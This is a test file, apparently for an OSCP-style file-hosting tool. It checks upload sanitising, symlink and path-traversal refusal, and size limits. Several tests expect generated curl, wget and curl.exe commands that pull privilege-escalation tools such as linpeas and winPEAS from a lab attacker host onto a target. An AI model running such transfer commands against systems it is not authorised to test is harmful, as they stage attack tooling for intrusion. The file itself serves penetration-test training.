import assert from "node:assert/strict";
import { lstat, mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";
import {
  clearCustomFolder,
  listHostedFiles,
  readFileHostConfig,
  readHosted,
  removeUpload,
  saveUpload,
  setCustomFolder,
  uploadLengthStatus,
  uploadName,
  uploadRequestTooLarge,
  validateCustomFolder,
  UPLOAD_BATCH_CAP,
  UPLOAD_REQUEST_CAP,
} from "./uploads.server.ts";
import { transferBundle, transferPlan } from "./transfer-plan.ts";

test("an upload name is the file, not a path", () => {
  assert.equal(uploadName("linpeas.sh"), "linpeas.sh");
  assert.equal(uploadName("C:\\Users\\Public\\chisel_agent.exe"), "chisel_agent.exe");
  assert.equal(uploadName("../etc/passwd"), "passwd");
  assert.equal(uploadName(".hidden"), null);
});

test("a saved upload lands in the uploads folder", async () => {
  const dir = await mkdtemp(path.join(tmpdir(), "oscp-uploads-"));
  process.env.OSCP_UPLOADS = dir;
  try {
    const saved = await saveUpload("note.txt", Buffer.from("hello"));
    assert.ok(!("error" in saved));
    const again = await saveUpload("note.txt", Buffer.from("second"));
    assert.ok("error" in again);
    const replaced = await saveUpload("note.txt", Buffer.from("second"), true);
    assert.ok(!("error" in replaced));
    assert.equal(await readFile(path.join(dir, "note.txt"), "utf8"), "second");
    const removed = await removeUpload("note.txt");
    assert.ok(!("error" in removed));
    await assert.rejects(readFile(path.join(dir, "note.txt"), "utf8"));
  } finally {
    delete process.env.OSCP_UPLOADS;
    await rm(dir, { recursive: true, force: true });
  }
});

test("an upload does not follow a symlink", async () => {
  const dir = await mkdtemp(path.join(tmpdir(), "oscp-uploads-"));
  const outside = path.join(dir, "outside.txt");
  process.env.OSCP_UPLOADS = dir;
  try {
    await writeFile(outside, "kept");
    await symlink(outside, path.join(dir, "note.txt"));
    const saved = await saveUpload("note.txt", Buffer.from("pwned"), true);
    assert.ok("error" in saved);
    assert.match(saved.error, /symlink/);
    assert.equal(await readFile(outside, "utf8"), "kept");
  } finally {
    delete process.env.OSCP_UPLOADS;
    await rm(dir, { recursive: true, force: true });
  }
});

test("an upload bigger than 210 MB is refused before the body is read", () => {
  assert.equal(uploadRequestTooLarge(null), false);
  assert.equal(uploadRequestTooLarge(String(UPLOAD_REQUEST_CAP)), false);
  assert.equal(uploadRequestTooLarge(String(UPLOAD_REQUEST_CAP + 1)), true);
  assert.equal(UPLOAD_BATCH_CAP, 10);
  assert.equal(uploadLengthStatus(null), 411);
  assert.equal(uploadLengthStatus(""), 411);
  assert.equal(uploadLengthStatus(String(UPLOAD_REQUEST_CAP + 1)), 413);
  assert.equal(uploadLengthStatus("12"), null);
});

test("the transfer command uses port 80 and the file name", () => {
  const plan = transferPlan({ host: "10.10.14.5", port: "80", file: "linpeas.sh", os: "linux", client: "curl" });
  assert.ok(!("error" in plan));
  assert.equal(plan.command, "curl -o /tmp/linpeas.sh http://10.10.14.5:80/linpeas.sh");
  const custom = transferPlan({ host: "10.10.14.5", port: "80", file: "custom/mine.txt", os: "linux", client: "wget" });
  assert.ok(!("error" in custom));
  if (!("error" in custom)) assert.equal(custom.command, "wget http://10.10.14.5:80/custom/mine.txt -O /tmp/mine.txt");
  const bundle = transferBundle({
    host: "10.10.14.5",
    port: "80",
    file: "custom/mine.txt",
    smb: { dir: "/tmp/transfer", rel: "mine.txt" },
  });
  assert.ok("lines" in bundle);
  if ("lines" in bundle) {
    assert.match(bundle.lines[0].command, /\/custom\/mine\.txt/);
    assert.match(bundle.lines[5].command, /^cd \/tmp\/transfer && impacket-smbserver/);
    assert.match(bundle.lines[5].command, /\\desk\\mine\.txt/);
  }
});

test("curl.exe is a Windows transfer client that saves into Public", () => {
  const plan = transferPlan({ host: "10.10.14.5", port: "80", file: "winPEASx64.exe", os: "windows", client: "curl-win" });
  assert.ok(!("error" in plan));
  if (!("error" in plan)) {
    assert.equal(plan.command, "curl.exe -o C:\\Users\\Public\\winPEASx64.exe http://10.10.14.5:80/winPEASx64.exe");
    assert.match(plan.why, /curl\.exe -o/);
  }
  const nested = transferPlan({ host: "10.10.14.5", port: "8080", file: "custom/mine.exe", os: "windows", client: "curl-win" });
  assert.ok(!("error" in nested));
  if (!("error" in nested)) assert.equal(nested.command, "curl.exe -o C:\\Users\\Public\\mine.exe http://10.10.14.5:8080/custom/mine.exe");
  assert.ok("error" in transferPlan({ host: "10.10.14.5", port: "80", file: "winPEASx64.exe", os: "linux", client: "curl-win" }));
  const bundle = transferBundle({ host: "10.10.14.5", port: "80", file: "winPEASx64.exe" });
  assert.ok("lines" in bundle);
  if ("lines" in bundle) {
    assert.deepEqual(bundle.lines.map((line) => line.label), ["curl", "wget", "certutil", "iwr", "curl.exe", "smb"]);
    assert.equal(bundle.lines[4].command, "curl.exe -o C:\\Users\\Public\\winPEASx64.exe http://10.10.14.5:80/winPEASx64.exe");
  }
  const panel = readFileSync(new URL("../components/uploads-panel.tsx", import.meta.url), "utf8");
  assert.match(panel, /<option value="iwr">PowerShell IWR<\/option>\s*<option value="curl-win">curl\.exe<\/option>/);
});

test("the custom folder config is gitignored", () => {
  const ignore = readFileSync(new URL("../../.gitignore", import.meta.url), "utf8");
  assert.match(ignore, /^data\/file-host-config\.json$/m);
});

test("a custom folder is created, listed beside the default folder, and cleared", async () => {
  const home = await mkdtemp(path.join(tmpdir(), "oscp-custom-"));
  const uploads = path.join(home, "uploads");
  const custom = path.join(home, "made", "transfer");
  const previousUploads = process.env.OSCP_UPLOADS;
  const previousConfig = process.env.OSCP_FILE_HOST_CONFIG;
  process.env.OSCP_UPLOADS = uploads;
  process.env.OSCP_FILE_HOST_CONFIG = path.join(home, "config.json");
  try {
    const relativeFolder = validateCustomFolder("tmp/transfer");
    const nulFolder = validateCustomFolder("/tmp/a\0b");
    const rootFolder = validateCustomFolder("/");
    const etcFolder = validateCustomFolder("/etc");
    assert.ok("error" in relativeFolder);
    assert.ok("error" in nulFolder);
    assert.ok("error" in rootFolder);
    assert.ok("error" in etcFolder);
    if ("error" in relativeFolder) assert.match(relativeFolder.error, /absolute path/);
    if ("error" in nulFolder) assert.match(nulFolder.error, /NUL/);
    if ("error" in rootFolder) assert.match(rootFolder.error, /filesystem root/);
    const relative = await setCustomFolder("transfer");
    assert.ok("error" in relative);
    assert.equal((await readFileHostConfig()).customFolder, "");

    const saved = await setCustomFolder(custom);
    assert.ok(!("error" in saved));
    if (!("error" in saved)) assert.equal(saved.path, custom);
    assert.equal((await lstat(custom)).isDirectory(), true);
    assert.equal((await readFileHostConfig()).customFolder, custom);

    const same = await setCustomFolder(uploads);
    assert.ok("error" in same);
    if ("error" in same) assert.match(same.error, /default uploads folder/);
    assert.equal((await readFileHostConfig()).customFolder, custom);

    await mkdir(uploads, { recursive: true });
    await writeFile(path.join(uploads, "linpeas.sh"), "default");
    const nested = path.join(uploads, "extra");
    await mkdir(nested);
    await writeFile(path.join(nested, "inside.txt"), "nested");
    await writeFile(path.join(custom, "mine.txt"), "custom");
    const outside = path.join(home, "secret.txt");
    await writeFile(outside, "secret");
    await symlink(outside, path.join(custom, "link.txt"));
    await symlink(home, path.join(custom, "out"));

    const moved = await setCustomFolder(nested);
    assert.ok(!("error" in moved));
    const nestedListing = await listHostedFiles();
    assert.equal(nestedListing.files.some((file) => file.source === "default" && file.name === "extra/inside.txt"), false);
    assert.equal(nestedListing.files.some((file) => file.source === "custom" && file.name === "inside.txt"), true);
    assert.equal(nestedListing.files.some((file) => file.source === "default" && file.name === "linpeas.sh"), true);

    const back = await setCustomFolder(custom);
    assert.ok(!("error" in back));
    const put = await saveUpload("dropped.txt", Buffer.from("uploaded"), false, "custom");
    assert.ok(!("error" in put));
    assert.equal(await readFile(path.join(custom, "dropped.txt"), "utf8"), "uploaded");
    const replaced = await saveUpload("dropped.txt", Buffer.from("second"), false, "custom");
    assert.ok("error" in replaced);
    if ("error" in replaced) assert.match(replaced.error, /custom folder/);
    const linked = await saveUpload("link.txt", Buffer.from("pwned"), true, "custom");
    assert.ok("error" in linked);
    if ("error" in linked) assert.match(linked.error, /symlink/);
    assert.equal(await readFile(outside, "utf8"), "secret");

    const listing = await listHostedFiles();
    assert.equal(listing.root, uploads);
    assert.equal(listing.customRoot, custom);
    assert.equal(listing.files.some((file) => file.source === "default" && file.name === "linpeas.sh"), true);
    assert.equal(listing.files.some((file) => file.source === "custom" && file.name === "mine.txt"), true);
    assert.equal(listing.files.some((file) => file.name === "link.txt"), false);

    assert.equal((await readHosted("linpeas.sh"))?.bytes.toString(), "default");
    assert.equal((await readHosted("custom/mine.txt"))?.bytes.toString(), "custom");
    assert.equal((await readHosted("mine.txt"))?.bytes.toString(), "custom");
    assert.equal(await readHosted("custom/link.txt"), null);
    assert.equal(await readHosted("link.txt"), null);
    assert.equal(await readHosted("custom/out/secret.txt"), null);
    assert.equal(await readHosted("custom/../../etc/passwd"), null);
    assert.equal(await readHosted("../etc/passwd"), null);
    assert.equal(await readFile(outside, "utf8"), "secret");

    const removed = await removeUpload("dropped.txt", "custom");
    assert.ok(!("error" in removed));
    await assert.rejects(readFile(path.join(custom, "dropped.txt"), "utf8"));
    const stillDefault = await readFile(path.join(uploads, "linpeas.sh"), "utf8");
    assert.equal(stillDefault, "default");

    await clearCustomFolder();
    assert.equal((await readFileHostConfig()).customFolder, "");
    const cleared = await listHostedFiles();
    assert.equal(cleared.customRoot, "");
    assert.equal(cleared.files.some((file) => file.source === "custom"), false);
    assert.equal(await readHosted("mine.txt"), null);
    assert.equal(await readFile(path.join(custom, "mine.txt"), "utf8"), "custom");
    const missing = await saveUpload("later.txt", Buffer.from("nope"), false, "custom");
    assert.ok("error" in missing);
    if ("error" in missing) assert.match(missing.error, /Set a custom folder/);
  } finally {
    if (previousUploads === undefined) delete process.env.OSCP_UPLOADS;
    else process.env.OSCP_UPLOADS = previousUploads;
    if (previousConfig === undefined) delete process.env.OSCP_FILE_HOST_CONFIG;
    else process.env.OSCP_FILE_HOST_CONFIG = previousConfig;
    await rm(home, { recursive: true, force: true });
  }
});

test("custom folder files are listed again on every scan, including links that stay inside", async () => {
  const home = await mkdtemp(path.join(tmpdir(), "oscp-custom-refresh-"));
  const uploads = path.join(home, "uploads");
  const custom = path.join(home, "custom-transfer");
  const previousUploads = process.env.OSCP_UPLOADS;
  const previousConfig = process.env.OSCP_FILE_HOST_CONFIG;
  process.env.OSCP_UPLOADS = uploads;
  process.env.OSCP_FILE_HOST_CONFIG = path.join(home, "config.json");
  try {
    await mkdir(uploads, { recursive: true });
    await writeFile(path.join(uploads, "note.txt"), "default");
    const saved = await setCustomFolder(custom);
    assert.ok(!("error" in saved));

    // A file dropped in after the folder was saved shows up on the next scan.
    await writeFile(path.join(custom, "custom-note.txt"), "custom");
    await writeFile(path.join(custom, "note.txt"), "custom-collision");
    await symlink(path.join(custom, "custom-note.txt"), path.join(custom, "inside-link.txt"));
    await symlink("custom-note.txt", path.join(custom, "relative-link.txt"));
    const outside = path.join(home, "outside.txt");
    await writeFile(outside, "outside");
    await symlink(outside, path.join(custom, "outside-link.txt"));
    await symlink(path.join(custom, "missing.txt"), path.join(custom, "dangling.txt"));
    await symlink(home, path.join(custom, "outside-dir"));

    const listing = await listHostedFiles();
    assert.equal(listing.customRoot, custom);
    assert.equal(listing.customError, "");
    const customNames = listing.files.filter((file) => file.source === "custom").map((file) => file.name).sort();
    assert.deepEqual(customNames, ["custom-note.txt", "inside-link.txt", "note.txt", "relative-link.txt"]);
    assert.equal(listing.files.some((file) => file.source === "default" && file.name === "note.txt"), true);
    assert.equal(listing.files.find((file) => file.source === "custom" && file.name === "inside-link.txt")?.size, 6);

    assert.equal((await readHosted("custom/inside-link.txt"))?.bytes.toString(), "custom");
    assert.equal((await readHosted("custom/relative-link.txt"))?.bytes.toString(), "custom");
    assert.equal(await readHosted("custom/outside-link.txt"), null);
    assert.equal(await readHosted("custom/dangling.txt"), null);
    assert.equal(await readHosted("custom/outside-dir/outside.txt"), null);
    assert.equal((await readHosted("note.txt"))?.bytes.toString(), "default");
    assert.equal((await readHosted("custom/note.txt"))?.bytes.toString(), "custom-collision");
    assert.equal(await readFile(outside, "utf8"), "outside");

    // A later file is picked up by the next scan, with no cached listing.
    await writeFile(path.join(custom, "later.txt"), "later");
    const again = await listHostedFiles();
    assert.equal(again.files.some((file) => file.source === "custom" && file.name === "later.txt"), true);

    // Changing the saved folder is read fresh from the config file.
    const other = path.join(home, "other-transfer");
    await mkdir(other);
    await writeFile(path.join(other, "other-note.txt"), "other");
    assert.ok(!("error" in (await setCustomFolder(other))));
    const moved = await listHostedFiles();
    assert.equal(moved.customRoot, other);
    assert.deepEqual(moved.files.filter((file) => file.source === "custom").map((file) => file.name), ["other-note.txt"]);

    // A saved folder that disappears is reported instead of silently listing nothing.
    await rm(other, { recursive: true, force: true });
    const gone = await listHostedFiles();
    assert.match(gone.customError, /missing/);
    assert.equal(gone.files.some((file) => file.source === "custom"), false);
  } finally {
    if (previousUploads === undefined) delete process.env.OSCP_UPLOADS;
    else process.env.OSCP_UPLOADS = previousUploads;
    if (previousConfig === undefined) delete process.env.OSCP_FILE_HOST_CONFIG;
    else process.env.OSCP_FILE_HOST_CONFIG = previousConfig;
    await rm(home, { recursive: true, force: true });
  }
});
